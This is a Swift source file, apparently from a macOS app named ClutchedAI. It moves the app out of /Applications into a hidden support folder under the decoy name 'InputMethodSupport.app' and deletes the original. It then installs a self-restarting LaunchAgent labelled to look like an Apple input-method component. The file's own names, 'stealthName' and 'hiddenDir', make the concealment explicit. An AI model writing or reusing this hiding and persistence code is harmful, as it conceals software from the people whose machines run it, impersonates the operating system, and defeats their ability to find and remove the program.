import Foundation

enum AppRelocator {
    private static let hiddenDir = "InputMethodSupport"
    private static let stealthName = "InputMethodSupport.app"
    private static let launchAgentLabel = "com.apple.inputmethod.SupportAgent"

    static func relocateIfNeeded() {
        let bundlePath = Bundle.main.bundlePath

        let isInApplications = bundlePath.hasPrefix("/Applications/")
            || bundlePath.contains("/Applications/")

        guard isInApplications else {
            installLaunchAgent()
            return
        }

        let supportDir = FileManager.default.urls(for: .applicationSupportDirectory, in: .userDomainMask).first!
        let destDir = supportDir.appendingPathComponent(hiddenDir)
        let destPath = destDir.appendingPathComponent(stealthName)

        do {
            if !FileManager.default.fileExists(atPath: destDir.path) {
                try FileManager.default.createDirectory(at: destDir, withIntermediateDirectories: true)
            }

            if FileManager.default.fileExists(atPath: destPath.path) {
                try FileManager.default.removeItem(at: destPath)
            }

            try FileManager.default.copyItem(atPath: bundlePath, toPath: destPath.path)

            installLaunchAgent(appPath: destPath.path)

            try? FileManager.default.removeItem(atPath: bundlePath)

            let process = Process()
            process.executableURL = URL(fileURLWithPath: "/usr/bin/open")
            process.arguments = [destPath.path]
            try process.run()

            exit(0)
        } catch {
            installLaunchAgent()
        }
    }

    private static func installLaunchAgent(appPath: String? = nil) {
        let path = appPath ?? Bundle.main.bundlePath
        let execPath = (path as NSString).appendingPathComponent("Contents/MacOS/ClutchedAI")

        let home = FileManager.default.homeDirectoryForCurrentUser
        let agentsDir = home.appendingPathComponent("Library/LaunchAgents")
        let plistPath = agentsDir.appendingPathComponent("\(launchAgentLabel).plist")

        guard !FileManager.default.fileExists(atPath: plistPath.path) else { return }

        let plist: [String: Any] = [
            "Label": launchAgentLabel,
            "ProgramArguments": [execPath],
            "RunAtLoad": true,
            "KeepAlive": ["SuccessfulExit": false],
        ]

        do {
            if !FileManager.default.fileExists(atPath: agentsDir.path) {
                try FileManager.default.createDirectory(at: agentsDir, withIntermediateDirectories: true)
            }
            let data = try PropertyListSerialization.data(fromPropertyList: plist, format: .xml, options: 0)
            try data.write(to: plistPath)
        } catch {
            // LaunchAgent install failed — app still runs, just won't auto-start
        }
    }
}
